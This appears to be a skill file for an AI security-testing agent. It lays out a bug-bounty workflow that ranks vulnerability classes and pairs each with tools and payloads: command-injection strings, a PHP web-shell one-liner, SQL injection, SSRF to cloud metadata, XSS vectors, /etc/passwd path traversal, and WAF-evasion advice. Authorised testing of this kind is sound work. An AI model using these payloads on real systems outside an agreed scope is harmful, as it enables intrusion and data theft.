---
name: bb-vuln-hunting
description: "Bug-bounty vulnerability hunting workflow (ported from HexStrike AI): test high-impact classes in priority order — RCE, SQLi, SSRF, IDOR, XSS, LFI, XXE, CSRF — each with its tools and concrete test scenarios/payloads. Invoke in vuln-analysis/exploitation against the endpoints and parameters recon found. Prove each by effect and respect approval gates for intrusive steps."
phase: vuln-analysis
offensive: true
tags: [bugbounty, vulnerabilities, sqli, xss, ssrf, rce, idor]
---

# Bug-bounty vulnerability hunting — by impact

Test highest-impact first. Each confirmed issue is a DAST finding with an
**effect** predicate (proof on the target), not an exit code. Intrusive/exploit
steps go through approval gates; record a tech/version fact before firing an
exploit tool.

| Priority | Class | Tools | Test scenarios / payloads |
|---|---|---|---|
| 10 | **RCE / injection** | nuclei, jaeles, sqlmap, commix | cmd inj `$(whoami)`,`` `id` ``,`;ls -la`; code inj `<?php system($_GET['cmd']);?>`; SSTI `{{7*7}}`,`${7*7}`,`#{7*7}` |
| 9 | **SQLi** | sqlmap, nuclei | union `' UNION SELECT 1,2,3--`; boolean `' AND 1=1-- / 1=2--`; time `' AND SLEEP(5)--` |
| 8 | **SSRF** | nuclei, ffuf, curl | internal `http://127.0.0.1:80`; **cloud metadata** `http://169.254.169.254/latest/meta-data/` (confirm via OOB); DNS exfil → your OOB URL |
| 8 | **IDOR** | arjun, paramspider, ffuf | numeric `id=1→2→../1`; UUID; base64 `id=MQ==`→`Mg==` |
| 7 | **XSS** | dalfox, nuclei | reflected `<script>alert(1)</script>`,`<img src=x onerror=alert(1)>`; stored; DOM `javascript:alert(1)` |
| 7 | **LFI** | ffuf, nuclei | `../../../../etc/passwd`, wrappers `php://filter/...`, null byte |
| 6 | **XXE** | nuclei, manual | external entity → file read / OOB |
| 5 | **CSRF** | nuclei, manual | missing/weak anti-CSRF token on state-changing requests |

## Discipline
- Confirm by **effect**: SSRF → the OOB callback or the metadata body returned;
  SQLi → a leaked DB name/row or a measured time delay; RCE → command output /
  OOB. A 200 with no effect is not a finding.
- OpSec: adapt payloads on WAF/403/429 (encoding, case, keyword swaps) — see
  `offensive-waf-bypass`; don't hammer the same blocked payload (dead-ends).
- Blind classes (SSRF/XXE/RCE): use the OOB webhook to prove the callback.
- record_finding with severity, the proving command_ids, and the `effect`.

Credit: workflow design adapted from HexStrike AI (MIT); see this folder's NOTICE.
